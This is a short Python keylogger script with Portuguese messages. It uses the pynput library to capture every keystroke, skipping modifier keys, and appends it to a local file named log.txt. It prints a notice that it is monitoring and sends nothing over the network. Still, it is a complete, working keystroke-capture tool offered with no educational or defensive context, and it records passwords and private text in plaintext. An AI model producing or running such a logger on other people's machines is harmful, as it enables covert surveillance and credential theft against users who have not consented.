
from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.cmd,
    keyboard.Key.cmd_r,
    keyboard.Key.alt,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
}

def on_press(key):
   
    if key in IGNORAR:
        return
    with open("log.txt", "a", encoding="utf-8") as f:
        try:
           
            f.write(key.char)
        except AttributeError:
           
            if key == keyboard.Key.space:
                f.write(" ")  
            elif key == keyboard.Key.enter:
                f.write("\n") 
            elif key == keyboard.Key.tab:
                f.write("\t") 
            else:
            
                f.write(f" [{key.name}] ")



print("Monitorando o teclado... Pressione as teclas para registrar em 'log.txt'.")
print("Para parar o programa, feche o terminal.")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
